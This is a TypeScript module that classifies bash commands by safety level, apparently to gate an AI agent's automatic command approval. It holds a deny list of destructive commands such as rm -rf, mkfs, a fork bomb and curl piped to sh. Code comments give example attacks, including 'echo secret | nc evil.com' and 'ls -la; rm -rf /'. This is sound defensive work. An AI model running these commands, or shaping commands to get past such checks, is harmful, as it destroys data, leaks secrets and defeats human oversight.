import { isPlainCdSegment, matchBenignRedirect } from "./bash-read-redirects.js";

// ─── YOLO Classifier — categorize bash commands by safety level ───

type BashSafetyLevel = "safe-read" | "safe-write" | "unsafe" | "dangerous";

export const DANGEROUS_PATTERNS = [
  /rm\s+-rf/,
  /rm\s+-r\s+\//,
  />\s*\/dev\/sd/,
  /mkfs\./,
  /dd\s+if=/,
  /:(){ :|:& };:/,
  /chmod\s+-R\s+777/,
  /curl.*\|\s*(ba)?sh/,
  /wget.*\|\s*(ba)?sh/,
  /git\s+push\s+--force/,
  /git\s+reset\s+--hard/,
  /git\s+clean\s+-[fd]/,
  />\s*\/etc\//,
  /sudo\s+rm/,
  /pkill\s+-9/,
  /kill\s+-9/,
  /shutdown/,
  /reboot/,
  /systemctl\s+(stop|disable|mask)/,
  /DROP\s+(TABLE|DATABASE)/i,
  /TRUNCATE\s+TABLE/i,
];

const SAFE_READ_PATTERNS = [
  /^(cat|head|tail|less|more|wc|stat|du|df)\s/,
  /^(ls|tree|locate|which|whereis|type)\s/,
  /^(grep|ag|ack|fgrep|egrep)\s/,
  /^(node|python|ruby|go|rustc|java|javac)\s+--version/,
  /^(npm|pnpm|yarn|cargo|pip|gem|brew)\s+(list|ls|info|show|view|outdated)(?:\s|$)/,
  /^pwd$/,
  /^whoami$/,
  /^date$/,
  /^(uname|hostname|id)\b/,
  /^echo\s/,
  /^env$/,
  /^printenv(?:\s|$)/,
];

/** Split a command conservatively enough to validate read-only argument shapes. */
function splitShellWords(input: string, rejectOptionExpansion = false): string[] | null {
  const words: string[] = [];
  let word = "";
  let quote: "'" | '"' | null = null;
  let hasWord = false;
  let optionsTerminated = false;

  for (let i = 0; i < input.length; i++) {
    const ch = input[i];
    if (quote === null && /\s/.test(ch)) {
      if (hasWord) {
        words.push(word);
        if (word === "--") optionsTerminated = true;
        word = "";
        hasWord = false;
      }
      continue;
    }
    if (ch === "\\" && quote !== "'") {
      const next = input[++i];
      if (next === undefined) return null;
      word += next;
      hasWord = true;
      continue;
    }
    // Before the option terminator, shell glob/brace expansion can introduce
    // new options (for example a filename --pre=processor). Quoted or escaped
    // metacharacters remain literal; rg/audit opt into this stricter check.
    if (rejectOptionExpansion && !optionsTerminated && quote === null && /[*?[\]{}]/.test(ch)) {
      return null;
    }
    // Single quotes make expansion syntax literal. Outside them, reject all
    // parameter/command expansion rather than let expansion change a vetted
    // git argument into an unsafe option or action at execution time.
    if (quote !== "'" && (ch === "$" || ch === "`")) return null;
    if (ch === "'" || ch === '"') {
      if (quote === null) {
        quote = ch;
        hasWord = true;
        continue;
      }
      if (quote === ch) {
        quote = null;
        continue;
      }
    }
    word += ch;
    hasWord = true;
  }

  if (quote !== null) return null;
  if (hasWord) words.push(word);
  return words;
}

const FIND_READ_FLAGS = new Set([
  "-H",
  "-L",
  "-P",
  "-E",
  "-X",
  "-d",
  "-s",
  "-follow",
  "-daystart",
  "-depth",
  "-xdev",
  "-mount",
  "-noleaf",
  "-ignore_readdir_race",
  "-noignore_readdir_race",
  "-warn",
  "-nowarn",
  "-empty",
  "-false",
  "-true",
  "-nouser",
  "-nogroup",
  "-readable",
  "-writable",
  "-executable",
  "-print",
  "-print0",
  "-ls",
  "-prune",
  "-quit",
  "!",
  "(",
  ")",
  ",",
  "-a",
  "-and",
  "-o",
  "-or",
  "-not",
]);
const FIND_ROOT_FLAGS = new Set(["-H", "-L", "-P", "-E", "-X", "-d", "-s"]);
const FIND_READ_VALUES = new Set([
  "-f",
  "-maxdepth",
  "-mindepth",
  "-regextype",
  "-name",
  "-iname",
  "-path",
  "-ipath",
  "-wholename",
  "-iwholename",
  "-lname",
  "-ilname",
  "-regex",
  "-iregex",
  "-type",
  "-xtype",
  "-perm",
  "-uid",
  "-gid",
  "-user",
  "-group",
  "-inum",
  "-links",
  "-size",
  "-fstype",
  "-amin",
  "-atime",
  "-cmin",
  "-ctime",
  "-mmin",
  "-mtime",
  "-newer",
  "-anewer",
  "-cnewer",
  "-samefile",
  "-printf",
  "-files0-from",
]);

/** Normalize shell spelling before accepting a closed set of read-only find predicates. */
function isSafeReadFindCommand(segment: string): boolean {
  const words = splitShellWords(segment.trim(), true);
  if (!words || words[0] !== "find" || words.includes("--")) return false;
  // Unknown actions fail closed, including quoted/escaped/fragmented -exec,
  // -delete and every file-output action. Dynamic option expansion also asks.
  let expressionStarted = false;
  for (let i = 1; i < words.length; i++) {
    const word = words[i];
    if (!expressionStarted && FIND_ROOT_FLAGS.has(word)) continue;
    if (!expressionStarted && word === "-f") {
      if (++i >= words.length) return false;
      continue;
    }
    if (FIND_READ_FLAGS.has(word)) {
      expressionStarted = true;
      continue;
    }
    if (FIND_READ_VALUES.has(word) || /^-newer[acmB][acmBt]$/.test(word)) {
      expressionStarted = true;
      if (++i >= words.length) return false;
      continue;
    }
    if (word.startsWith("-") || expressionStarted) return false;
    // Before the expression, ordinary operands are search roots.
  }
  return true;
}

const RG_READ_FLAGS = new Set([
  "--auto-hybrid-regex",
  "--binary",
  "--block-buffered",
  "--byte-offset",
  "--case-sensitive",
  "--column",
  "--count",
  "--count-matches",
  "--crlf",
  "--debug",
  "--files",
  "--files-with-matches",
  "--files-without-match",
  "--fixed-strings",
  "--follow",
  "--heading",
  "--help",
  "--hidden",
  "--ignore-case",
  "--ignore-file-case-insensitive",
  "--include-zero",
  "--invert-match",
  "--json",
  "--line-buffered",
  "--line-number",
  "--line-regexp",
  "--messages",
  "--mmap",
  "--multiline",
  "--multiline-dotall",
  "--no-config",
  "--no-filename",
  "--no-heading",
  "--no-ignore",
  "--no-ignore-dot",
  "--no-ignore-exclude",
  "--no-ignore-files",
  "--no-ignore-global",
  "--no-ignore-parent",
  "--no-ignore-vcs",
  "--no-line-number",
  "--no-messages",
  "--no-mmap",
  "--no-pcre2-unicode",
  "--no-require-git",
  "--no-unicode",
  "--null",
  "--null-data",
  "--one-file-system",
  "--only-matching",
  "--passthru",
  "--pcre2",
  "--pcre2-unicode",
  "--pretty",
  "--quiet",
  "--search-zip",
  "--smart-case",
  "--stats",
  "--text",
  "--trace",
  "--trim",
  "--type-list",
  "--unicode",
  "--unrestricted",
  "--version",
  "--vimgrep",
  "--with-filename",
  "--word-regexp",
]);
const RG_READ_VALUES = new Set([
  "--after-context",
  "--before-context",
  "--color",
  "--colors",
  "--context",
  "--context-separator",
  "--dfa-size-limit",
  "--encoding",
  "--engine",
  "--field-context-separator",
  "--field-match-separator",
  "--file",
  "--glob",
  "--iglob",
  "--ignore-file",
  "--max-columns",
  "--max-count",
  "--max-depth",
  "--max-filesize",
  "--path-separator",
  "--regex-size-limit",
  "--regexp",
  "--replace",
  "--sort",
  "--sortr",
  "--threads",
  "--type",
  "--type-not",
]);
const RG_READ_SHORT_FLAGS = new Set("0abcFHhIiLlNnoPpqSsUuvVwzx".split(""));
// Options whose short spelling consumes a value are handled before flags.
const RG_READ_SHORT_VALUES = new Set("ABCEefgjmMrtT".split(""));

/** Unknown options are gated rather than inferred safe from a command name. */
function hasReadOnlyOptions(
  args: string[],
  flags: ReadonlySet<string>,
  values: ReadonlySet<string>,
  allowOperands: boolean,
  shortFlags: ReadonlySet<string> = new Set(),
  shortValues: ReadonlySet<string> = new Set(),
): boolean {
  for (let i = 0; i < args.length; i++) {
    const arg = args[i];
    if (arg === "--") return allowOperands;
    if (arg.startsWith("--")) {
      const equals = arg.indexOf("=");
      const option = equals < 0 ? arg : arg.slice(0, equals);
      if (equals < 0 && flags.has(option)) continue;
      if (!values.has(option)) return false;
      if (equals >= 0) continue;
      if (++i >= args.length || args[i].startsWith("-")) return false;
      continue;
    }
    if (arg.startsWith("-") && arg !== "-") {
      for (let j = 1; j < arg.length; j++) {
        const option = arg[j];
        if (shortValues.has(option)) {
          if (j === arg.length - 1 && (++i >= args.length || args[i].startsWith("-"))) {
            return false;
          }
          break;
        }
        if (!shortFlags.has(option)) return false;
      }
      continue;
    }
    if (!allowOperands) return false;
  }
  return true;
}

function isSafeReadRgCommand(segment: string, allowArgumentless: boolean): boolean {
  const words = splitShellWords(segment.trim(), true);
  if (!words || words[0] !== "rg" || (words.length === 1 && !allowArgumentless)) return false;
  // In particular, --pre and --hostname-bin execute a program; they never
  // inherit safe-read status from rg's usual search behavior.
  return hasReadOnlyOptions(
    words.slice(1),
    RG_READ_FLAGS,
    RG_READ_VALUES,
    true,
    RG_READ_SHORT_FLAGS,
    RG_READ_SHORT_VALUES,
  );
}

const AUDIT_READ_FLAGS = new Set([
  "--json",
  "--parseable",
  "--production",
  "--dev",
  "--no-dev",
  "--offline",
  "--prefer-offline",
  "--ignore-scripts",
  "--no-progress",
  "--no-color",
  "--color",
  "--verbose",
  "--quiet",
  "--workspaces",
  "--include-workspace-root",
]);
const AUDIT_READ_VALUES = new Set([
  "--audit-level",
  "--omit",
  "--include",
  "--registry",
  "--workspace",
  "--groups",
  "--level",
  "--severity",
]);

function isSafeReadAuditCommand(segment: string): boolean {
  const words = splitShellWords(segment.trim(), true);
  if (!words || !["npm", "pnpm", "yarn", "cargo", "pip", "gem", "brew"].includes(words[0])) {
    return false;
  }
  if (words[1] !== "audit") return false;
  // audit fix / --fix / --fix=... are write actions. Only known read flags
  // and their values pass; positional sub-actions and unknown flags ask.
  return hasReadOnlyOptions(words.slice(2), AUDIT_READ_FLAGS, AUDIT_READ_VALUES, false);
}

const GIT_LIST_STANDALONE_OPTIONS = new Set([
  "--all",
  "--color",
  "--column",
  "--ignore-case",
  "--no-abbrev",
  "--no-color",
  "--no-column",
  "--omit-empty",
  "--remotes",
  "--show-current",
  "--verbose",
  "-a",
  "-r",
  "-v",
  "-vv",
]);

const GIT_LIST_VALUE_OPTIONS = new Set([
  "--contains",
  "--format",
  "--merged",
  "--no-contains",
  "--no-merged",
  "--points-at",
  "--sort",
]);

const GIT_SAFE_GLOBAL_OPTIONS = new Set(["--no-pager", "--no-optional-locks"]);

function isSafeGitListArgs(args: string[]): boolean {
  let listMode = false;
  let positionalOnly = false;

  for (let i = 0; i < args.length; i++) {
    const arg = args[i];
    if (positionalOnly) continue;
    if (arg === "--") {
      if (!listMode) return false;
      positionalOnly = true;
      continue;
    }
    if (arg === "-l" || arg === "--list") {
      listMode = true;
      continue;
    }
    if (GIT_LIST_STANDALONE_OPTIONS.has(arg)) continue;
    if (
      [...GIT_LIST_STANDALONE_OPTIONS, ...GIT_LIST_VALUE_OPTIONS].some((option) =>
        arg.startsWith(`${option}=`),
      )
    ) {
      continue;
    }
    if (GIT_LIST_VALUE_OPTIONS.has(arg)) {
      if (++i >= args.length) return false;
      continue;
    }
    if (listMode && !arg.startsWith("-")) continue;
    return false;
  }

  return true;
}

/**
 * Git is safe-read only for an explicit read subcommand and a read-only
 * argument shape. In particular, branch/tag positional creation and all
 * remote sub-actions fail closed instead of inheriting safety from the
 * subcommand name.
 */
function isSafeReadGitCommand(segment: string): boolean {
  const words = splitShellWords(segment.trim());
  if (!words || words[0] !== "git") return false;

  let subcommandIndex = 1;
  while (GIT_SAFE_GLOBAL_OPTIONS.has(words[subcommandIndex])) subcommandIndex++;

  const subcommand = words[subcommandIndex];
  const args = words.slice(subcommandIndex + 1);
  const hasWriteOrExecutionOption = (gitArgs: string[]) =>
    gitArgs.some(
      (arg) =>
        arg === "--ext-diff" ||
        arg === "--textconv" ||
        arg === "--output" ||
        arg.startsWith("--output="),
    );
  if (["status", "log", "diff", "show", "blame", "rev-parse", "describe"].includes(subcommand)) {
    return !hasWriteOrExecutionOption(args);
  }
  if (subcommand === "stash") {
    return args[0] === "list" && !hasWriteOrExecutionOption(args.slice(1));
  }
  if (subcommand === "branch" || subcommand === "tag") return isSafeGitListArgs(args);
  if (subcommand === "remote") {
    return args.every((arg) => arg === "-v" || arg === "--verbose");
  }
  return false;
}

/**
 * Allow the common documentation reader `sed -n '1,200p' file`, not arbitrary
 * sed programs: scripts can write files (`w`), execute commands (`e`), or edit
 * in place (`-i`). Keep the accepted expression to one numeric/end-of-file
 * address or range followed by print, and reject subsequent option arguments.
 */
function isSafeReadSedCommand(segment: string): boolean {
  const words = splitShellWords(segment.trim());
  if (!words || words[0] !== "sed" || words[1] !== "-n") return false;

  const scriptIndex = words[2] === "-e" ? 3 : 2;
  const script = words[scriptIndex];
  if (!script || !/^(?:\d+|\$)(?:,(?:\d+|\$))?p$/.test(script)) return false;

  const files = words.slice(scriptIndex + 1);
  if (files[0] === "--") return true;
  // Expansion before an explicit `--` can produce sed options (for example,
  // `*` matching a file named `-e...`). A literal path keeps its vetted shape.
  return files.every((file) => file === "-" || (!file.startsWith("-") && !/[*?[\]{}]/.test(file)));
}

/** file can also compile and overwrite a magic database; only vetted reads are safe. */
function isSafeReadFileCommand(segment: string): boolean {
  const words = splitShellWords(segment.trim(), true);
  if (!words || words[0] !== "file" || words.length < 2) return false;
  const flags = new Set([
    "--brief",
    "--mime",
    "--mime-type",
    "--mime-encoding",
    "--extension",
    "--keep-going",
    "--dereference",
    "--no-dereference",
    "--no-buffer",
    "--no-pad",
    "--print0",
    "--raw",
    "--special-files",
    "--help",
    "--version",
  ]);
  const valueFlags = new Set([
    "-m",
    "-M",
    "-f",
    "-F",
    "-e",
    "-P",
    "--magic-file",
    "--files-from",
    "--separator",
    "--exclude",
    "--exclude-quiet",
    "--parameter",
  ]);
  for (let i = 1; i < words.length; i++) {
    const word = words[i];
    if (word === "--") return true;
    if (word === "-" || !word.startsWith("-")) continue;
    if (flags.has(word) || /^-[biIkLhnN0rsv]+$/.test(word)) continue;
    if (valueFlags.has(word)) {
      if (++i >= words.length) return false;
      // The tokenizer treats -- as ending option expansion checks. Here it is
      // only an option value, so later globs could still introduce -C.
      if (words[i] === "--") return false;
      continue;
    }
    if (/^-[mMfFeP].+/.test(word)) continue;
    const equals = word.indexOf("=");
    if (equals > 0 && valueFlags.has(word.slice(0, equals))) continue;
    return false;
  }
  return true;
}

function matchesSafeReadPattern(segment: string, allowArgumentless = false): boolean {
  return (
    isSafeReadFileCommand(segment) ||
    isSafeReadGitCommand(segment) ||
    isSafeReadFindCommand(segment) ||
    isSafeReadSedCommand(segment) ||
    isSafeReadRgCommand(segment, allowArgumentless) ||
    isSafeReadAuditCommand(segment) ||
    SAFE_READ_PATTERNS.some(
      (pattern) => pattern.test(segment) || (allowArgumentless && pattern.test(`${segment} `)),
    )
  );
}

const SAFE_WRITE_PATTERNS = [
  /^(git\s+(add|commit|stash\s+(save|push)))/,
  /^mkdir\s/,
  /^touch\s/,
  /^(npm|pnpm|yarn)\s+(install|add|remove|uninstall|run|test|build|lint|format)/,
  /^(cargo|go|pip|gem)\s+(build|test|install|run|fmt|clippy|vet)/,
  /^(tsc|eslint|prettier|vitest|jest|mocha|pytest)\b/,
  /^make\b/,
  /^(cp|mv)\s/,
];

// ─── Shell metacharacter scanner ──────────────────────────────────
//
// A1 hardening: classifyBashCommand previously ran SAFE_READ_PATTERNS
// against the whole command string, so `ls -la; rm -rf /` would
// match /^ls\s/ and be returned as safe-read. We now scan the command
// once with quote/escape awareness:
//
//   - top-level `;`, `&&`, `||`, newline split the command into
//     segments. Every segment must independently classify as safe
//     for the whole command to be safe.
//   - command substitution (` ` ` or `$(` ) outside single quotes, redirection
//     (`>` `>>` `<` `<<`), process substitution (`<(` `>(`), and
//     pipe-to-shell (`| sh`, `| bash`, ...) flag the command as
//     dangerous. The exception is the allowlisted read-only redirections
//     in bash-read-redirects.ts (`< file`, `2>/dev/null`, `2>&1`, ...),
//     which are stripped and recorded per segment instead.
//   - single quotes make command-substitution syntax literal; double quotes
//     do not. Other quoted and backslash-escaped metacharacters are ignored —
//     `echo "a; b"` is a single segment.
//
// This is intentionally detection-only, not a full shell parser. We
// only need to find unquoted metacharacters and split safely.

const PIPE_SHELL_COMMAND_RE =
  /^(sh|bash|zsh|dash|ksh|fish|python|python3|node|nodejs|ruby|perl|php)\b/;

interface ScanResult {
  segments: string[];
  /** Parallel to `segments`: the segment had a benign redirection stripped out. */
  redirected: boolean[];
  dangerous: boolean;
}

/** Apply Bash line continuation before inspecting shell syntax. */
function normalizeShellLineContinuations(input: string): string {
  let normalized = "";
  let quote: "'" | '"' | null = null;

  for (let i = 0; i < input.length; i++) {
    const ch = input[i];
    const next = input[i + 1];

    // Backslash-newline remains literal inside single quotes.
    if (quote === "'") {
      if (ch === quote) quote = null;
      normalized += ch;
      continue;
    }

    if (ch === "\\") {
      if (next === "\n") {
        i++;
        continue;
      }
      if (next === "\r" && input[i + 2] === "\n") {
        i += 2;
        continue;
      }

      // Preserve other escapes verbatim and do not treat an escaped quote as
      // changing the quote state used by this normalization pass.
      normalized += ch;
      if (next !== undefined) {
        normalized += next;
        i++;
      }
      continue;
    }

    if (ch === "'" || ch === '"') {
      if (quote === null) quote = ch;
      else if (quote === ch) quote = null;
    }
    normalized += ch;
  }

  return normalized;
}

export function scanShellCommand(input: string): ScanResult {
  const normalizedInput = normalizeShellLineContinuations(input);
  const segments: string[] = [];
  const redirected: boolean[] = [];
  let buf = "";
  let dangerous = false;
  let segmentRedirected = false;
  let i = 0;
  // Track top-level quote state. We do NOT recurse into nested
  // command substitutions for classification — the presence of `$(`
  // or backticks already marks the command dangerous.
  let quote: "'" | '"' | null = null;

  const flush = () => {
    const s = buf.trim();
    if (s.length > 0) {
      segments.push(s);
      redirected.push(segmentRedirected);
    }
    buf = "";
    segmentRedirected = false;
  };
  // Strip an allowlisted read-only redirection (see bash-read-redirects.ts);
  // the caller then requires the remaining segment to be safe-read.
  const consumeBenignRedirect = (): boolean => {
    const redirect = matchBenignRedirect(normalizedInput, i, buf);
    if (!redirect) return false;
    buf = `${buf.slice(0, buf.length - redirect.fdPrefixLength)} `;
    segmentRedirected = true;
    i = redirect.end;
    return true;
  };

  while (i < normalizedInput.length) {
    const ch = normalizedInput[i];
    const next = normalizedInput[i + 1];

    if (quote === null) {
      // Escape: skip the next character
      if (ch === "\\" && next !== undefined) {
        buf += ch + next;
        i += 2;
        continue;
      }
      // Enter quote
      if (ch === "'" || ch === '"') {
        quote = ch;
        buf += ch;
        i++;
        continue;
      }
      // Command substitution: backtick or $(
      if (ch === "`" || (ch === "$" && next === "(")) {
        dangerous = true;
        buf += ch;
        i++;
        continue;
      }
      // Process substitution: <( or >(
      if ((ch === "<" || ch === ">") && next === "(") {
        dangerous = true;
        buf += ch;
        i++;
        continue;
      }
      // Redirection
      if (ch === ">" || ch === "<") {
        if (consumeBenignRedirect()) continue;
        dangerous = true;
        buf += ch;
        i++;
        continue;
      }
      // Top-level separators
      if (ch === ";" || ch === "\n") {
        flush();
        i++;
        continue;
      }
      if ((ch === "&" && next === "&") || (ch === "|" && next === "|")) {
        flush();
        i += 2;
        continue;
      }
      // `&>` redirects both streams; only a /dev/null discard is benign.
      if (ch === "&" && next === ">") {
        if (consumeBenignRedirect()) continue;
        dangerous = true;
        buf += ch;
        i++;
        continue;
      }
      // Background `&` is treated like `;`
      if (ch === "&") {
        flush();
        i++;
        continue;
      }
      buf += ch;
      i++;
      continue;
    }

    // Inside single quotes, every character other than the closing quote is
    // literal. In particular, `$(` and backticks do not execute.
    if (quote === "'") {
      if (ch === quote) quote = null;
      buf += ch;
      i++;
      continue;
    }

    // Inside double quotes, escapes still suppress substitution syntax, but
    // unescaped `$(` and backticks execute and must fail closed.
    if (ch === "\\" && next !== undefined) {
      buf += ch + next;
      i += 2;
      continue;
    }
    if (ch === "`" || (ch === "$" && next === "(")) {
      dangerous = true;
      buf += ch;
      i++;
      continue;
    }
    if (ch === quote) {
      quote = null;
      buf += ch;
      i++;
      continue;
    }
    buf += ch;
    i++;
  }

  flush();
  // An unclosed quote means we stopped recognizing separators/metacharacters
  // partway through (pipes, `;`, redirection inside the dangling quote were
  // swallowed). Treat malformed shell syntax as dangerous rather than risk
  // misclassifying it as safe.
  if (quote !== null) dangerous = true;
  return { segments, redirected, dangerous };
}

/** Split only on real shell pipes, preserving pipes inside quotes or escapes. */
function splitUnquotedPipes(input: string): string[] {
  const parts: string[] = [];
  let buf = "";
  let quote: "'" | '"' | null = null;

  for (let i = 0; i < input.length; i++) {
    const ch = input[i];
    const next = input[i + 1];
    if (ch === "\\" && quote !== "'" && next !== undefined) {
      buf += ch + next;
      i++;
      continue;
    }
    if (ch === "'" || ch === '"') {
      if (quote === null) quote = ch;
      else if (quote === ch) quote = null;
      buf += ch;
      continue;
    }
    if (ch === "|" && quote === null) {
      parts.push(buf.trim());
      buf = "";
      continue;
    }
    buf += ch;
  }

  parts.push(buf.trim());
  return parts;
}

function classifySegment(segment: string): BashSafetyLevel {
  if (DANGEROUS_PATTERNS.some((p) => p.test(segment))) return "dangerous";

  // Pipe handling FIRST: every command in the pipe must independently
  // classify as safe-read for the segment to count as safe-read. This has to
  // run before the whole-segment SAFE_READ/SAFE_WRITE match below, because
  // those patterns are head-anchored (e.g. /^echo\s/) and would match
  // `echo secret | nc evil.com` on its `echo ` head while ignoring the
  // `| nc ...` exfil tail — declaring a piped-to-network command safe-read.
  // We did not split on `|` in the scanner because pipes are not statement
  // boundaries; they're per-segment data flow.
  const parts = splitUnquotedPipes(segment);
  if (parts.length > 1) {
    // A pipe part may be an argument-less command (`ls`, `pwd`) whose trailing
    // space was stripped along with the `|`. Test each part both as-is (for
    // `$`-anchored patterns like /^pwd$/) and with a trailing space appended
    // (for `\s`-delimited patterns like /^ls\s/), so neither form is missed.
    if (parts.slice(1).some((part) => PIPE_SHELL_COMMAND_RE.test(part))) return "dangerous";
    const partIsSafeRead = (p: string) => matchesSafeReadPattern(p, true);
    return parts.every(partIsSafeRead) ? "safe-read" : "unsafe";
  }

  // A segment may be an argument-less read (`ls`, `cat < file` once the
  // redirection is stripped); test it with a trailing space like pipe parts.
  if (matchesSafeReadPattern(segment, true)) return "safe-read";
  if (SAFE_WRITE_PATTERNS.some((p) => p.test(segment))) return "safe-write";
  return "unsafe";
}

const SAFETY_RANK: Record<BashSafetyLevel, number> = {
  "safe-read": 3,
  "safe-write": 2,
  unsafe: 1,
  dangerous: 0,
};

function minSafety(a: BashSafetyLevel, b: BashSafetyLevel): BashSafetyLevel {
  return SAFETY_RANK[a] <= SAFETY_RANK[b] ? a : b;
}

export function classifyBashCommand(command: string): BashSafetyLevel {
  const trimmed = command.trim();
  if (trimmed.length === 0) return "unsafe";

  // Whole-command dangerous patterns (e.g. `curl ... | sh`) need to
  // be checked against the raw text because some of them span
  // separators we would split on.
  if (DANGEROUS_PATTERNS.some((p) => p.test(trimmed))) return "dangerous";
  const scan = scanShellCommand(trimmed);
  if (scan.dangerous) return "dangerous";
  if (scan.segments.length === 0) return "unsafe";

  // Every top-level segment must independently classify. The whole
  // command's safety is the minimum across segments. A segment that had a
  // benign redirection stripped only keeps that allowance when it is safe-read.
  const levels = scan.segments.map((seg, index): BashSafetyLevel | "cd" => {
    if (isPlainCdSegment(seg)) return "cd";
    const level = classifySegment(seg);
    return scan.redirected[index] && level !== "safe-read" ? "dangerous" : level;
  });
  let overall: BashSafetyLevel = "safe-read";
  for (const level of levels) {
    if (level === "dangerous") return "dangerous";
    if (level !== "cd") overall = minSafety(overall, level);
  }
  // `cd <plain dir>` is read-only only as a prefix of an all-read command.
  // Git after cd is excluded: another repository's config can run programs
  // (fsmonitor, textconv, pager), which is why `git -C dir` is gated too.
  if (levels.includes("cd")) {
    const reads = scan.segments.filter((_, index) => levels[index] !== "cd");
    const prefixOnly = levels[levels.length - 1] !== "cd" && overall === "safe-read";
    const touchesGit = reads.some((seg) =>
      splitUnquotedPipes(seg).some((part) => /^git(?:\s|$)/.test(part)),
    );
    if (!prefixOnly || touchesGit) overall = minSafety(overall, "unsafe");
  }
  return overall;
}
